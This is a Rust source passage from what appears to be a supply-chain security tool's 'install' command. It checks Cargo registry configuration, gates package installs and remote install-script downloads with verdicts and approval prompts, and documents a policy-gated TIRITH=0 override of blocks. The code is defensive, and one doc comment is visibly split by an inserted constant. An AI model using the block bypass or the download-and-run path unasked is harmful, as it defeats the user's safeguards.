                return Some(issue);
            }
        }
        if trimmed.starts_with('[') {
            continue;
        }
        let Some((key, value)) = split_setting(trimmed) else {
            continue;
        };
        pending = Some((
            key.trim().to_ascii_lowercase().replace('_', "-"),
            value.trim().to_string(),
        ));
    }
    if let Some((key, value)) = pending {
        if let Some(issue) = setting_issue(&key, &value) {
            return Some(issue);
        }
    }
    None
}

fn detect_cargo_registry_configuration(cwd: Option<&Path>) -> Option<String> {
    if let Ok(value) = std::env::var("CARGO_REGISTRY_DEFAULT") {
        if !value.trim().is_empty() && value.trim() != "crates-io" {
            return Some("CARGO_REGISTRY_DEFAULT selects another registry".to_string());
        }
    }
    if let Ok(value) = std::env::var("CARGO_REGISTRIES_CRATES_IO_INDEX") {
        if !value.trim().is_empty() && !expected_registry_url(PackageManager::Cargo, &value) {
            return Some(
                "CARGO_REGISTRIES_CRATES_IO_INDEX selects a non-official index".to_string(),
            );
        }
    }

    let mut paths = configuration_candidates(cwd, Path::new(".cargo/config.toml"));
    paths.extend(configuration_candidates(cwd, Path::new(".cargo/config")));
    if let Ok(cargo_home) = std::env::var("CARGO_HOME") {
        if !cargo_home.trim().is_empty() {
            paths.push(PathBuf::from(&cargo_home).join("config.toml"));
            paths.push(PathBuf::from(cargo_home).join("config"));
        }
    }
    if let Some(home) = home::home_dir() {
        paths.push(home.join(".cargo/config.toml"));
        paths.push(home.join(".cargo/config"));
    }
    paths.sort();
    paths.dedup();
    for path in paths {
        let content = match read_source_config(&path) {
            Ok(Some(content)) => content,
            Ok(None) => continue,
            Err(reason) => return Some(reason),
        };
        if let Some(reason) = cargo_config_source_issue(&content) {
            return Some(format!("{}: {reason}", path.display()));
        }
    }
    None
}

fn cargo_config_source_issue(content: &str) -> Option<String> {
    let parsed: toml::Value = match toml::from_str(content) {
        Ok(parsed) => parsed,
        Err(error) => return Some(format!("source configuration could not be parsed: {error}")),
    };
    if parsed.get("include").is_some() {
        return Some(
            "cargo config include requires recursive source verification and is treated as unverified"
                .to_string(),
        );
    }
    if let Some(http) = parsed.get("http") {
        for key in ["proxy", "cainfo", "proxy-cainfo"] {
            if http.get(key).is_some() {
                return Some(format!(
                    "http.{key} changes the transport used to fetch registry bytes"
                ));
            }
        }
        if http
            .get("check-revoke")
            .and_then(toml::Value::as_bool)
            .is_some_and(|enabled| !enabled)
        {
            return Some(
                "http.check-revoke disables certificate revocation checks for registry fetches"
                    .to_string(),
            );
        }
    }
    if let Some(default) = parsed
        .get("registry")
        .and_then(|value| value.get("default"))
        .and_then(toml::Value::as_str)
    {
        if default != "crates-io" {
            return Some("registry.default selects another registry".to_string());
        }
    }
    if let Some(crates_io) = parsed
        .get("source")
        .and_then(|value| value.get("crates-io"))
    {
        if crates_io.get("replace-with").is_some() {
            return Some("source.crates-io.replace-with redirects registry bytes".to_string());
        }
        if let Some(registry) = crates_io.get("registry").and_then(toml::Value::as_str) {
            if !expected_registry_url(PackageManager::Cargo, registry) {
                return Some("source.crates-io.registry selects a non-official origin".to_string());
            }
        }
    }
    if let Some(index) = parsed
        .get("registries")
        .and_then(|value| value.get("crates-io"))
        .and_then(|value| value.get("index"))
        .and_then(toml::Value::as_str)
    {
        if !expected_registry_url(PackageManager::Cargo, index) {
            return Some("registries.crates-io.index selects a non-official index".to_string());
        }
    }
    None
}

/// Outcome of the verdict gate.
enum ProceedDecision {
    /// Proceed with the install.
    Go,
    /// Do not install; exit with this code.
    Stop(i32),
}

/// Apply the verdict gate, consistent with `tirith check`: Block refuses (unless
/// policy + `TIRITH=0` bypass), Warn/WarnAck need `--yes` or an interactive `y`,
/// Allow proceeds.
fn decide_proceed(
    verdict: &Verdict,
    policy: &Policy,
    interactive: bool,
    yes: bool,
    json: bool,
) -> ProceedDecision {
    match verdict.action {
        Action::Allow => ProceedDecision::Go,

        Action::Block => {
            // Policy-gated `TIRITH=0` bypass (same as `tirith check`); a
            // non-interactive session needs the extra policy opt-in.
            let bypass_set = std::env::var("TIRITH").ok().as_deref() == Some("0");
            let bypass_allowed =
                policy.allow_bypass_env && (interactive || policy.allow_bypass_env_noninteractive);
            if bypass_set && bypass_allowed {
                if !json {
                    eprintln!(
                        "tirith install: BLOCK bypassed via TIRITH=0 (policy permits) — \
                         proceeding against advice."
                    );
                }
                ProceedDecision::Go
            } else {
                if !json {
                    eprintln!(
                        "tirith install: refusing to install — the analysis BLOCKED \
                         this transaction (see findings above)."
                    );
                    if policy.allow_bypass_env {
                        eprintln!("  to override against advice: TIRITH=0 tirith install ...");
                    }
                }
                ProceedDecision::Stop(1)
            }
        }

        Action::Warn | Action::WarnAck => {
            if yes {
                if !json {
                    eprintln!(
                        "tirith install: proceeding past {} warning(s) (--yes).",
                        verdict.findings.len()
                    );
                }
                return ProceedDecision::Go;
            }
            if !interactive {
                if !json {
                    eprintln!(
                        "tirith install: {} warning(s) — not installing in a \
                         non-interactive session. Re-run with --yes to proceed.",
                        verdict.findings.len()
                    );
                }
                return ProceedDecision::Stop(2);
            }
            // Interactive acknowledgement, mirroring `tirith check`.
            eprint!(
                "tirith install: proceed with {} warning(s) and install? [y/N] ",
                verdict.findings.len()
            );
            let mut input = String::new();
            if std::io::stdin().read_line(&mut input).is_err() {
                eprintln!("tirith install: could not read confirmation — not installing.");
                return ProceedDecision::Stop(2);
            }
            if matches!(input.trim(), "y" | "Y" | "yes" | "Yes") {
                ProceedDecision::Go
            } else {
                eprintln!("tirith install: cancelled — nothing was installed.");
                ProceedDecision::Stop(2)
            }
        }
    }
}

fn confirm_package_manager_task_approval(
    challenge: tirith_core::task_boundary::PackageManagerApprovalChallenge,
    argv: &InstallArgv,
    interactive: bool,
    yes: bool,
    json: bool,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> Result<
    tirith_core::task_boundary::PackageManagerApprovalChannel,
    tirith_core::task_boundary::BoundaryAuthorizationError,
> {
    if yes {
        return challenge.confirm_cli(
            tirith_core::task_boundary::PackageManagerApprovalKind::Unattended,
            "",
        );
    }
    if !interactive {
        if !json {
            eprintln!(
                "tirith install: task policy requires approval for '{}' — not installing in a non-interactive session. Re-run with --yes to approve.",
                install_command_for_human_with_compiled(argv, compiled),
            );
        }
        return Err(tirith_core::task_boundary::BoundaryAuthorizationError::ApprovalRequired);
    }

    let prompt = format!(
        "tirith install: task policy requires approval to run '{}'. Proceed? [y/N] ",
        install_command_for_human_with_compiled(argv, compiled),
    );
    challenge.confirm_cli(
        tirith_core::task_boundary::PackageManagerApprovalKind::Interactive,
        &prompt,
    )
}

/// Take a before-install checkpoint, run the real install via `runner`, then
/// report — the *record* and *run* steps.
///
/// The checkpoint is best-effort and NOT a sandbox / rollback — it only makes
/// the change inspectable (`tirith checkpoint diff <id>`).
fn run_and_record(
    plan: &InstallPlan,
    cwd: Option<&str>,
    json: bool,
    online: bool,
    runner: &dyn InstallRunner,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> i32 {
    let command_display = install_command_for_human_with_compiled(&plan.argv, compiled);
    // Authorization is part of the install boundary; the checkpoint is a
    // filesystem write. Do not mutate checkpoint state until the exact final
    // argv has yielded a typed permit that the production runner will carry to
    // the sole spawn seam.
    if let Err(e) = runner.authorize_before_checkpoint(&plan.argv.program, &plan.argv.args) {
        if !json {
            eprintln!(
                "tirith install: failed to authorize '{}': {}",
                install_value_for_human_with_compiled(&plan.argv.program, compiled),
                install_value_for_human_with_compiled(&e.to_string(), compiled),
            );
        } else {
            let _ = emit_combined_json(
                plan,
                online,
                Some(OutcomeRecord {
                    ran: false,
                    exit_code: None,
                    checkpoint_id: None,
                    stdout: None,
                    stderr: None,
                    spawn_error: Some(e.to_string()),
                }),
                compiled,
            );
        }
        return 1;
    }
    // --- RECORD: before-install checkpoint ---
    let checkpoint_id = match cwd {
        Some(dir) => {
            let trigger = format!("install {}", plan.analysis_command);
            match tirith_core::checkpoint::create(&[dir], Some(&trigger)) {
                Ok(meta) => {
                    if !json {
                        eprintln!(
                            "tirith install: checkpoint {} taken ({} file(s)) — \
                             before/after record only, not a sandbox.",
                            install_value_for_human_with_compiled(&meta.id, compiled),
                            meta.file_count,
                        );
                    }
                    Some(meta.id)
                }
                Err(e) => {
                    // A record, not a gate — report and continue.
                    if !json {
                        eprintln!(
                            "tirith install: checkpoint skipped (non-fatal): {}",
                            install_value_for_human_with_compiled(&e.to_string(), compiled),
                        );
                    }
                    None
                }
            }
        }
        None => None,
    };

    // --- RUN: the real install ---
    if !json {
        eprintln!("tirith install: running '{command_display}' ...");
    }
    // PR #121 fix-list item 3 — JSON mode CAPTURES child stdout/stderr into the
    // outcome envelope, else its progress lines break single-document parsing.
    let run_output = match runner.run(
        &plan.argv.program,
        &plan.argv.args,
        /* capture = */ json,
    ) {
        Ok(out) => out,
        Err(e) => {
            if !json {
                eprintln!(
                    "tirith install: failed to run '{}': {}",
                    install_value_for_human_with_compiled(&plan.argv.program, compiled),
                    install_value_for_human_with_compiled(&e.to_string(), compiled),
                );
            } else {
                // Spawn failure still gets a single parseable envelope.
                let _ = emit_combined_json(
                    plan,
                    online,
                    Some(OutcomeRecord {
                        ran: false,
                        exit_code: None,
                        checkpoint_id: checkpoint_id.as_deref(),
                        stdout: None,
                        stderr: None,
                        spawn_error: Some(e.to_string()),
                    }),
                    compiled,
                );
            }
            return 1;
        }
    };
    let exit_code = match run_output.exit_code {
        Some(code) => code,
        None => {
            if !json {
                eprintln!(
                    "tirith install: '{}' did not return an exit code \
                     (terminated by signal).",
                    install_value_for_human_with_compiled(&plan.argv.program, compiled),
                );
            }
            1
        }
    };

    if json {
        // PR #121 fix-list item 3 — emit ONE envelope holding analysis + outcome
        // (with captured child output embedded), so a consumer parses one document.
        let outcome = OutcomeRecord {
            ran: true,
            exit_code: Some(exit_code),
            checkpoint_id: checkpoint_id.as_deref(),
            stdout: run_output.stdout.as_deref(),
            stderr: run_output.stderr.as_deref(),
            spawn_error: None,
        };
        // A JSON-write failure must not report `0` success — surface exit 1 if the
        // envelope didn't reach the consumer (a non-zero install exit is kept).
        if !emit_combined_json(plan, online, Some(outcome), compiled) && exit_code == 0 {
            return 1;
        }
    } else {
        let after = if exit_code == 0 {
            "completed".to_string()
        } else {
            format!("exited {exit_code}")
        };
        eprintln!("tirith install: '{command_display}' {after}.");
        if let Some(id) = &checkpoint_id {
            eprintln!(
                "  before/after record: tirith checkpoint diff {}",
                install_value_for_human_with_compiled(id, compiled),
            );
        }
    }

    exit_code
}

/// One install transaction's outcome record, for the JSON envelope (borrowed
/// fields).
struct OutcomeRecord<'a> {
    /// `true` if the runner spawned (even on non-zero/signal exit); `false` on a
    /// spawn failure (`spawn_error` set, `exit_code` `None`).
    ran: bool,
    exit_code: Option<i32>,
    checkpoint_id: Option<&'a str>,
    stdout: Option<&'a str>,
    stderr: Option<&'a str>,
    spawn_error: Option<String>,
}

/// Emit the single `{"analysis":..,"outcome":..}` JSON envelope (PR #121
/// fix-list item 3). Returns `false` on a write failure. `outcome` is `None`
/// when the install never ran (the field is still present as `null` for a
/// The caveat every npm identity/provenance rendering carries, aliased to the
/// core constant so this surface, `cli::package`, and C17's npm provenance
/// receipt cannot drift into implying different things.
const NPM_BYTES_NOT_BOUND_CAVEAT: &str =
    tirith_core::provenance::npm_facts::NPM_BYTES_NOT_BOUND_CAVEAT;

/// The C13 npm `dist` facts for one planned package, when the online resolver
/// attached registry provenance. `None` offline, for a non-npm ecosystem, or
/// for a packument with no `dist` object.
fn npm_dist_facts_of(
    risk: &tirith_core::package_risk::RiskBreakdown,
) -> Option<&tirith_core::provenance::npm_facts::NpmDistFacts> {
    match &risk.api_signals {
        tirith_core::package_risk::ApiSignals::Available { provenance } => {
            provenance.npm_dist.as_ref()
        }
        _ => None,
    }
}

/// stable shape).
fn emit_combined_json(
    plan: &InstallPlan,
    online: bool,
    outcome: Option<OutcomeRecord>,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> bool {
    #[derive(Clone, Copy, serde::Serialize)]
    struct ArgvEnvelope<'a> {
        program: &'a str,
        args: &'a [String],
    }
    #[derive(serde::Serialize)]
    struct PackageOut<'a> {
        ecosystem: String,
        name: &'a str,
        #[serde(skip_serializing_if = "Option::is_none")]
        version: Option<&'a str>,
        risk_score: u32,
        risk_level: &'a str,
        /// C13: npm registry identity/provenance FACTS, when the registry
        /// supplied any. Parsed, never verified.
        #[serde(skip_serializing_if = "Option::is_none")]
        npm_dist: Option<&'a tirith_core::provenance::npm_facts::NpmDistFacts>,
        /// Present exactly when `npm_dist` is, so no consumer can read an
        /// integrity or signature value as a claim about the installed bytes.
        #[serde(skip_serializing_if = "Option::is_none")]
        npm_identity_caveat: Option<&'static str>,
    }
    #[derive(serde::Serialize)]
    struct AnalysisEnvelope<'a> {
        kind: &'a str,
        manager: &'a str,
        argv: ArgvEnvelope<'a>,
        // Kept for schema compatibility. Consumers that need exact argument
        // identity should use `argv`, because this field is display text.
        command: &'a str,
        sandboxed: bool,
        online: bool,
        packages: Vec<PackageOut<'a>>,
        verdict: &'a Verdict,
        notes: &'a [String],
        coverage: &'a tirith_core::install_txn::InstallCoverage,
        // M6 ch1 — for backends with no registry adapter, embed the same banner
        // the human output shows so a JSON consumer can detect weak coverage.
        #[serde(skip_serializing_if = "Option::is_none")]
        signals_note: Option<&'a str>,
    }
    #[derive(serde::Serialize)]
    struct OutcomeEnvelope<'a> {
        kind: &'a str,
        manager: &'a str,
        argv: ArgvEnvelope<'a>,
        // Kept for schema compatibility; see `AnalysisEnvelope::command`.
        command: &'a str,
        sandboxed: bool,
        ran: bool,
        #[serde(skip_serializing_if = "Option::is_none")]
        exit_code: Option<i32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        checkpoint_id: Option<&'a str>,
        verdict_action: String,
        // Child output captured in JSON mode.
        #[serde(skip_serializing_if = "Option::is_none")]
        stdout: Option<&'a str>,
        #[serde(skip_serializing_if = "Option::is_none")]
        stderr: Option<&'a str>,
        #[serde(skip_serializing_if = "Option::is_none")]
        spawn_error: Option<&'a str>,
    }
    #[derive(serde::Serialize)]
    struct CombinedEnvelope<'a> {
        schema_version: u32,
        kind: &'a str,
        status: &'a str,
        executed: bool,
        exit_code: Option<i32>,
        analysis: AnalysisEnvelope<'a>,
        // `null` when the install did not run; key always present for a stable shape.
        outcome: Option<OutcomeEnvelope<'a>>,
    }

    let packages = plan
        .packages
        .iter()
        .map(|p| {
            let npm_dist = npm_dist_facts_of(&p.risk);
            PackageOut {
                ecosystem: p.reference.ecosystem.to_string(),
                name: &p.reference.name,
                version: p.reference.version.as_version_str(),
                risk_score: p.risk.score,
                risk_level: p.risk.risk_level,
                npm_dist,
                npm_identity_caveat: npm_dist.map(|_| NPM_BYTES_NOT_BOUND_CAVEAT),
            }
        })
        .collect();

    // Own the banner at this scope so its borrow outlives the move into the envelope.
    let signals_banner_owned: Option<String> = if plan.manager.lacks_registry_adapter() {
        Some(plan.manager.no_registry_adapter_banner())
    } else {
        None
    };
    let analysis = AnalysisEnvelope {
        kind: "install_analysis",
        manager: plan.manager.label(),
        argv: ArgvEnvelope {
            program: &plan.argv.program,
            args: &plan.argv.args,
        },
        command: &plan.analysis_command,
        sandboxed: false,
        online,
        packages,
        verdict: &plan.verdict,
        notes: &plan.notes,
        coverage: &plan.coverage,
        signals_note: signals_banner_owned.as_deref(),
    };

    // Own `spawn_error` at this scope so its borrow outlives the closure below.
    let spawn_error_owned: Option<String> = outcome.as_ref().and_then(|o| o.spawn_error.clone());
    let executed = outcome.as_ref().is_some_and(|outcome| outcome.ran);
    let exit_code = outcome.as_ref().and_then(|outcome| outcome.exit_code);
    let status = match outcome.as_ref() {
        None => "not_run",
        Some(outcome) if !outcome.ran => "spawn_failed",
        Some(outcome) if outcome.exit_code.is_none() => "signal_terminated",
        Some(_) => "exited",
    };
    let outcome_env = outcome.map(|o| OutcomeEnvelope {
        kind: "install_outcome",
        manager: plan.manager.label(),
        argv: ArgvEnvelope {
            program: &plan.argv.program,
            args: &plan.argv.args,
        },
        command: &plan.analysis_command,
        sandboxed: false,
        ran: o.ran,
        exit_code: o.exit_code,
        checkpoint_id: o.checkpoint_id,
        verdict_action: format!("{:?}", plan.verdict.action),
        stdout: o.stdout,
        stderr: o.stderr,
        spawn_error: spawn_error_owned.as_deref(),
    });

    let combined = CombinedEnvelope {
        schema_version: 2,
        kind: "install",
        status,
        executed,
        exit_code,
        analysis,
        outcome: outcome_env,
    };

    let mut combined = match serde_json::to_value(combined) {
        Ok(value) => value,
        Err(error) => serde_json::json!({
            "schema_version": 2,
            "kind": "install",
            "analysis_complete": false,
            "analysis_incomplete": true,
            "error": error.to_string(),
        }),
    };
    append_install_policy_diagnostics_json(&mut combined, compiled);
    tirith_core::output_contract::redact_projection(
        &mut combined,
        tirith_core::output_contract::Projection::Install,
        compiled,
    );
    let combined = tirith_core::verdict::bound_json_value_for_output(combined);
    write_json_stdout(&combined)
}

// url form — delegates to the existing `tirith run` machinery

/// The `url` form: download-and-run an install script. Does NOT re-implement
/// download/execution — delegates to [`tirith_core::runner`] (size cap, timeout,
/// SHA-256, static analysis, interpreter allowlist, [`Receipt`], confirm prompt).
/// `tirith install` adds a download-shaped preflight verdict on top (a BLOCK
/// refuses before any download); `runner::run`'s own prompt gates execution.
#[cfg(unix)]
fn run_url(
    args: &[String],
    _online: bool,
    _offline: bool,
    json: bool,
    no_exec: bool,
    sha256: Option<String>,
) -> i32 {
    let url = match args {
        [single] => single.as_str(),
        [] => {
            eprintln!("tirith install: no URL given.");
            eprintln!("  try: tirith install url https://get.example-tool.sh");
            return 2;
        }
        _ => {
            eprintln!(
                "tirith install: the url form takes exactly one URL \
                 (got {} arguments).",
                args.len()
            );
            return 2;
        }
    };

    // Executed child bytes can never share structured stdout with a trusted JSON
    // envelope. Refuse before preflight, DNS, download, or confirmation so this
    // mode emits exactly one Tirith-owned document.
    if json && !no_exec {
        let _ = write_json_stdout(&build_live_url_json_refusal());
        return 1;
    }

    let cwd = std::env::current_dir()
        .ok()
        .map(|p| p.display().to_string());
    let interactive = is_terminal::is_terminal(std::io::stderr());
    let _policy_diagnostic_capture = tirith_core::policy::PolicyDiagnosticCapture::start();

    // --- ANALYZE: URL preflight ---
    // Analyze the URL as a *download* (`curl -fsSL <url>`), NOT a pipe-to-shell
    // (which would make CurlPipeShell fire on every URL). The real script body is
    // analyzed by `runner::run` after download.
    //
    // M4 PR #120 fix-6 (CodeRabbit Major TOCTOU): `preflight_url` returns BOTH the
    // verdict AND the policy snapshot it discovered, so the bypass/agent-rules/
    // audit calls below all run against the SAME snapshot (a second
    // `Policy::discover` opened a TOCTOU window).
    let (mut preflight, policy) = preflight_url(url, cwd.as_deref(), interactive);
    tirith_core::policy::freeze_captured_policy_dlp_patterns(&policy.dlp_custom_patterns);
    let output_dlp =
        tirith_core::redact::CompiledCustomPatterns::new_silent(&policy.dlp_custom_patterns);
    if !json {
        emit_install_policy_diagnostics_human(&output_dlp);
    }

    // C12: the SAME owned download-and-launch transition `tirith run` guards.
    // Both spellings end in the typed authorized runner entry point immediately
    // above `download_bounded`, so gating one and not the other would leave the
    // second as a way to walk around an enforcing gate by swapping two words.
    // The boundary token stays `remote_script_run` because the transition is the
    // same one, not an `install`-flavoured cousin of it.
    //
    // Placed above the preflight print, the agent-rules pass, and the audit
    // write: everything below has already resolved the policy but not yet
    // contacted a host, so a refusal here costs nothing and reveals nothing. The
    // policy is the snapshot `preflight_url` returned, so this shares the one
    // discovery the rest of the function was built around instead of opening a
    // second TOCTOU window.
    let run_binding =
        match runner::remote_run_boundary_binding(url, sha256.as_deref(), no_exec, None) {
            Ok(binding) => binding,
            Err(error) => {
                if json {
                    let _ = print_url_transaction_json(
                        url,
                        &preflight,
                        None,
                        Some(error.as_str()),
                        &policy.dlp_custom_patterns,
                    );
                } else {
                    let error = tirith_core::output::sanitize_human_field_with_compiled(
                        &error,
                        &output_dlp,
                    );
                    eprintln!("tirith install: invalid remote-script request: {error}");
                }
                return 1;
            }
        };
    let run_operation = run_binding.operation();
    let pending_authorization =
        match tirith_core::task_boundary::prepare_locally_derived_boundary_authorization::<
            tirith_core::task_boundary::RemoteScriptRunBoundary,
        >(
            &run_operation,
            &policy.task_gate,
            &tirith_core::task_analysis::TaskAnalysisContext::default(),
        ) {
            Ok(pending) => {
                if let Err(error) =
                    tirith_core::audit::log_task_boundary_assessment(pending.assessment())
                {
                    tirith_core::audit::audit_diagnostic(format!(
                        "task-boundary audit append failed: {error}"
                    ));
                }
                pending
            }
            Err(error) => {
                if let Some(assessment) = error.assessment() {
                    if let Err(audit_error) =
                        tirith_core::audit::log_task_boundary_assessment(assessment)
                    {
                        tirith_core::audit::audit_diagnostic(format!(
                            "task-boundary audit append failed: {audit_error}"
                        ));
                    }
                }
                return report_install_authorization_refusal(
                    tirith_core::task_boundary::OwnedBoundary::RemoteScriptRun,
                    &error,
                    "any download",
                    &output_dlp,
                );
            }
        };
    // What the gate refused tightens the capsule the downloaded script would run
    // in, exactly as in `tirith run`. Empty unless the gate is enforcing.
    let task_denied_effects = pending_authorization.assessment().enforced_denied_effects();

    // M4 item 8 chunk 3 — stamp the caller origin before the audit write, else
    // audit lines land in the "unknown" bucket.
    preflight.agent_origin = Some(tirith_core::agent_origin::resolve_cli_origin(interactive));

    // M4 item 8 chunk 3 — enforce `agent_rules.deny` on the URL path (no-op on
    // Allowed/Unspecified). Runs BEFORE the bypass block so a deny-forced Block
    // can still be `TIRITH=0`-bypassed. M4 PR #120 fix-6 (Greptile P1): mirror the
    // bypass-skip — under `TIRITH=0` the raw verdict wins, no re-Block. Pins:
    // `install_agent_rules_deny_skipped_under_tirith_bypass_today` (pkg) /
    // `install_url_agent_rules_deny_skipped_under_tirith_bypass_today` (url).
    if !preflight.bypass_honored {
        tirith_core::escalation::apply_agent_rules(&mut preflight, &policy);
    }

    if !json {
        print_url_preflight_human(url, &preflight, &output_dlp);
    }

    // Decide the block/bypass *before* auditing so a `TIRITH=0`-bypassed BLOCK
    // is recorded as bypassed rather than logged as `bypass_honored: false`.
    let blocked_and_refused = if preflight.action == Action::Block {
        let bypass_set = std::env::var("TIRITH").ok().as_deref() == Some("0");
        let bypass_allowed =
            policy.allow_bypass_env && (interactive || policy.allow_bypass_env_noninteractive);
        if bypass_set && bypass_allowed {
            // Bypassed — stamp so the audit entry is honest.
            preflight.bypass_requested = true;
            preflight.bypass_honored = true;
            false
        } else {
            true
        }
    } else {
        false
    };

    // A failed audit write is a non-fatal notice (the transaction proceeds).
    if let Err(e) = tirith_core::audit::log_verdict(
        &preflight,
        &format!("install url {url}"),
        None,
        None,
        &policy.dlp_custom_patterns,
    ) {
        if !json {
            let error = tirith_core::output::sanitize_human_field_with_compiled(
                &e.to_string(),
                &output_dlp,
            );
            eprintln!(
                "tirith install: audit log not written (non-fatal): {}",
                error,
            );
        }
    }

    // A blocking preflight that was not bypassed refuses before any download.
    if blocked_and_refused {
        if json {
            let _ = print_url_transaction_json(
                url,
                &preflight,
                None,
                None,
                &policy.dlp_custom_patterns,
            );
        } else {
            eprintln!(
                "tirith install: refusing to download — the URL preflight \
                 BLOCKED this transaction (see findings above)."
            );
        }
        return 1;
    }
    if preflight.action == Action::Block && !json {
        eprintln!(
            "tirith install: URL preflight BLOCK bypassed via TIRITH=0 \
             (policy permits) — proceeding against advice."
        );
    }

    // `runner::run`'s own confirmation prompt is the acknowledgement; no second
    // prompt here.
    if preflight.action != Action::Allow && !json {
        eprintln!(
            "tirith install: URL preflight raised {} finding(s) — the script \
             body will be analyzed and you will be asked to confirm before it runs.",
            preflight.findings.len()
        );
    }

    // --- RECORD + RUN: delegate to the safe runner ---
    // `runner::run` re-analyzes the downloaded script, writes a Receipt, and
    // (unless --no-exec) prompts on /dev/tty before executing.
    let opts = RunOptions {
        url: url.to_string(),
        no_exec,
        interactive,
        expected_sha256: sha256,
        // Live URL installation uses the same verified, content-bound capsule
        // executor as `tirith run`; there is no uncontained fallback.
        exec_fn: None,
    };
    let verified_executor: tirith_core::runner::VerifiedScriptExecutor =
        Box::new(move |invocation, reviewed, authorizer| {
            crate::cli::run::capsuled_exec_tightened(
                invocation,
                reviewed,
                authorizer,
                &task_denied_effects,
            )
        });
    match runner::run_with_authorized_verified_executor(
        opts,
        None,
        pending_authorization,
        &run_operation,
        verified_executor,
    ) {
        Ok(result) => {
            let presentation_patterns =
                tirith_core::policy::captured_policy_dlp_patterns_or(&policy.dlp_custom_patterns);
            let json_ok = if json {
                print_url_transaction_json(
                    url,
                    &preflight,
                    Some(&result),
                    None,
                    &presentation_patterns,
                )
            } else {
                if result.executed {
                    eprintln!(
                        "tirith install: install script executed (receipt {}).",
                        tirith_core::receipt::short_hash(&result.receipt.sha256)
                    );
                } else if result.refused {
                    eprintln!(
                        "tirith install: install script execution refused by body policy (receipt {}).",
                        tirith_core::receipt::short_hash(&result.receipt.sha256)
                    );
                } else {
                    eprintln!(
                        "tirith install: install script downloaded and recorded, \
                         not executed (receipt {}).",
                        tirith_core::receipt::short_hash(&result.receipt.sha256)
                    );
                }
                true
            };
            let effective_complete = runner_effective_complete(&result);
            let outcome_code = if !effective_complete {
                1
            } else if result.executed || result.refused {
                result.exit_code.unwrap_or(1)
            } else {
                0
            };
            // A JSON-write failure must not report `0` success — surface exit 1 if
            // the outcome didn't reach the consumer (a non-zero script exit is kept).
            if !json_ok && outcome_code == 0 {
                1
            } else {
                outcome_code
            }
        }
        Err(e) => {
            let presentation_patterns =
                tirith_core::policy::captured_policy_dlp_patterns_or(&policy.dlp_custom_patterns);
            let presentation_dlp =
                tirith_core::redact::CompiledCustomPatterns::new_silent(&presentation_patterns);
            if json {
                let _ = print_url_transaction_json(
                    url,
                    &preflight,
                    None,
                    Some(e.as_str()),
                    &presentation_patterns,
                );
            } else {
                emit_install_policy_diagnostics_human(&presentation_dlp);
                let error =
                    tirith_core::output::sanitize_human_field_with_compiled(&e, &presentation_dlp);
                eprintln!("tirith install: {error}");
            }
            1
        }
    }
}

#[cfg(unix)]
fn build_live_url_json_refusal() -> serde_json::Value {
    tirith_core::verdict::bound_json_value_for_output(serde_json::json!({
        "schema_version": 2,
        "kind": "install_url",
        "action": Action::Block,
        // No URL/body analysis ran: this is an operational protocol refusal,
        // never a completed security verdict.
        "analysis_complete": false,
        "analysis_incomplete": true,
        "runner_error": false,
        "refused": true,
        "executed": false,
        "exit_code": Action::Block.exit_code(),
        "error": "install URL JSON output is inspection-only; pass --no-exec or omit --format json before executing"
    }))
}

/// On non-Unix the `url` form is unavailable (the safe runner is Unix-only);
/// npm/pip/cargo still work.
#[cfg(not(unix))]
fn run_url(
    _args: &[String],
    _online: bool,
    _offline: bool,
    _json: bool,
    _no_exec: bool,
    _sha256: Option<String>,
) -> i32 {
    eprintln!(
        "tirith install: the url form is only available on Unix. \
         Use `tirith install npm|pip|cargo` instead."
    );
    2
}

/// Single-quote a value for a synthesized POSIX shell command so it is analyzed
/// as one argument (embedded `'` → `'\''`); else a URL with `&`/`;`/backtick/
/// space would tokenize as shell syntax and produce spurious findings.
fn shell_single_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\\''"))
}

/// Analyze a URL as a download (not a pipe-to-shell) and return the verdict.
/// Unit-testable without the network — offline `engine::analyze`, no fetch.
fn preflight_url(url: &str, cwd: Option<&str>, interactive: bool) -> (Verdict, Policy) {
    let ctx = AnalysisContext {
        // Download shape so a legitimate installer URL doesn't trip the
        // pipe-to-shell rule; single-quoted so shell metacharacters in the URL
        // are one argument, not syntax. The body is analyzed by the runner later.
        input: format!("curl -fsSL {}", shell_single_quote(url)),
        shell: tirith_core::tokenize::ShellType::Posix,
        scan_context: ScanContext::Exec,
        raw_bytes: None,
        interactive,
        cwd: cwd.map(|s| s.to_string()),
        file_path: None,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::Unread,
        python_inspect_inherited: tirith_core::engine::python_inspect_env_active(),
        cdpath_inherited: tirith_core::engine::cdpath_env_active(),
        interactive_comments: true,
    };
    // M4 PR #120 fix-6 (CodeRabbit Major TOCTOU): return the engine-discovered
    // policy so the caller's bypass/agent-rules/audit calls share one snapshot.
    engine::analyze_returning_policy(&ctx)
}

// output

/// Strict single-line rendering for any attacker-influenced install value.
/// Raw argv, audit records, and JSON stay lossless; only terminal-facing text
/// drops control sequences, deceptive Unicode, and row-breaking newlines.
fn install_value_for_human(value: &str) -> String {
    super::sanitize_for_human_output(value, false)
}

/// Quote each structured argv token, then apply the strict terminal display
/// filter. Execution continues to use [`InstallArgv::program`] and
/// [`InstallArgv::args`] directly; this string is display-only.
#[cfg(test)]
fn install_command_for_human(argv: &InstallArgv) -> String {
    install_value_for_human(&argv.display())
}

fn install_value_for_human_with_compiled(
    value: &str,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> String {
    tirith_core::output::sanitize_human_field_with_compiled(value, compiled)
}

fn install_command_for_human_with_compiled(
    argv: &InstallArgv,
    compiled: &tirith_core::redact::CompiledCustomPatterns,
) -> String {
    let command = tirith_core::redact::redact_sanitize_redact_command_with_compiled(
        &argv.display(),
        compiled,
    );
    tirith_core::output::sanitize_human_field_with_compiled(&command, compiled)
}

/// A short, well-known example package per manager, for the usage hint.
fn example_package(manager: PackageManager) -> &'static str {
    match manager {
        PackageManager::Npm => "left-pad",
        PackageManager::Pip => "requests",
        PackageManager::Cargo => "ripgrep",
        PackageManager::Apt => "nginx",
        PackageManager::Brew => "ripgrep",
        PackageManager::Dnf => "httpd",
        PackageManager::Yum => "httpd",
        PackageManager::Pacman => "firefox",
        PackageManager::Scoop => "neovim",
        PackageManager::Docker => "alpine:latest",
        PackageManager::Go => "github.com/spf13/cobra@latest",
    }
}

